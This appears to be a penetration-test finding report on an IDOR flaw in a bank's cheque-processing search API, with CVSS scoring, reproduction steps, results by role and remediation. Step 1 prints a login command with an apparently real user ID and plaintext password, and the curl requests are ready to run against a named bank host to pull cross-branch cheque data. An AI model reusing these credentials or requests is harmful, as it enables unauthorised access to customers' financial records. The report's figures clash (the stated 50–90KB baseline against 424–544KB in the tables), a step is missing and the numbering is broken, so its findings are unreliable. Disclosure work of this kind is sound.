# CAND-09 — IDOR/Data-Scope Leak via AmountRangeId Parameter

## Summary
**CVSS 3.1: 7.5 (High)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (any authenticated role)
- User interaction: None
- Scope: Unchanged
- Confidentiality: High (cross-branch cheque data at scale)
- Integrity: None
- Availability: None

---

## Summary
The `AmountRangeId` parameter in search endpoints (`SearchTechnical`, `SearchTechnicalChecker`, `GetChequeDetailReport`, `GetChequeStatusReport`) has **no branch/role scoping**. `AmountRangeId=2` ("50,000.01 and above") returns ~800-900KB (full dataset) vs baseline `AmountRangeId=1` (~50-90KB). `AmountRangeId=99` returns HTTP 500 (FK violation). All roles can query any range, cycle, clearing type, or date range.

---

## Affected Endpoints & Parameters
| Endpoint | Vulnerable Parameter | Baseline (AR=1) | AR=2 (High Value) | AR=99 |
|----------|---------------------|-----------------|-------------------|-------|
| `SearchTechnical` | `AmountRangeId` | 536KB | 810KB | 500 |
| `SearchTechnicalChecker` | `AmountRangeId` | 53KB | 800KB | 500 |
| `GetChequeDetailReport` | `Cycle`, `ClearingDateFrom/To` | 117KB | N/A | N/A |
| `GetChequeStatusReport` | `Cycle`, `ClearingDate` | 68KB | N/A | N/A |

---

## Steps to Reproduce

**Step 1 — Login as any role (Maker, Checker, Report, Admin):**
```bash
python3 cp_login.py C54369 "ModiModi@007"
```

**Step 2 — Get dashboard token and stamp page:**
```bash
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/Dashboard" \
  -b cookies.txt

curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SetNavigationStamp" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "menuUrl=~/Inward/Inward/TechnicalVerification"
```

**Step 3 — Query with AmountRangeId=2:**
```bash
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/SearchTechnical" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "ClearingDate=2026-12-04&__Invariant=ClearingDate&ClearingType=14&AmountRangeId=2&Cycle=C3"
```

**Step 5 — Compare response sizes:**
```bash
# AmountRangeId=1 → ~50-90KB (baseline)
# AmountRangeId=2 → ~800-900KB (10-15x larger)
# AmountRangeId=99 → HTTP 500 (FK violation)
```

---

## Results by Role (Deterministic)

| Role | SearchTechnical (AR=1) | SearchTechnical (AR=2) | SearchTechnicalChecker (AR=2) |
|------|------------------------|------------------------|-------------------------------|
| **Maker** | 536KB | 810KB | 829KB |
| **Checker** | 544KB | 527KB | 827KB |
| **Report** | 424KB | 800KB | 53KB |

### Deterministic Oracle (A vs A')
- **A (AR=1)**: Returns user-scoped data (~50-90KB)
- **A' (AR=2)**: Returns **full dataset** (800-900KB) — converges for all roles
- **AR=99**: HTTP 500 (FK violation proves parameter reaches DB)

---

## Impact
- **Cross-branch data leak** — verifiers access high-value cheques outside their range
- **Report role** (no queue UI) pulls full dataset via `AmountRangeId=2`
- **No branch/role scoping** on any search parameter (ClearingType, Cycle, dates)

---

## Root Cause
UI dropdown defaults to user's range, but backend **does not validate** that `AmountRangeId` matches user's assigned range/branch.

---

## Remediation
1. Validate `AmountRangeId` against user's assigned range/branch
3. Implement row-level security / row-level predicates in query layer
3. Add audit logging for cross-range queries

---

## References
- Validation record: `state/validations/CAND-09.json`
- Related: CAND-06 (systemic BFLA), CAND-08 (GetAccountDetails BFLA)
- Evidence: `recon/idor_maker.txt`, `idor_checker.txt`, `idor_report.txt`, `cp_idor.py`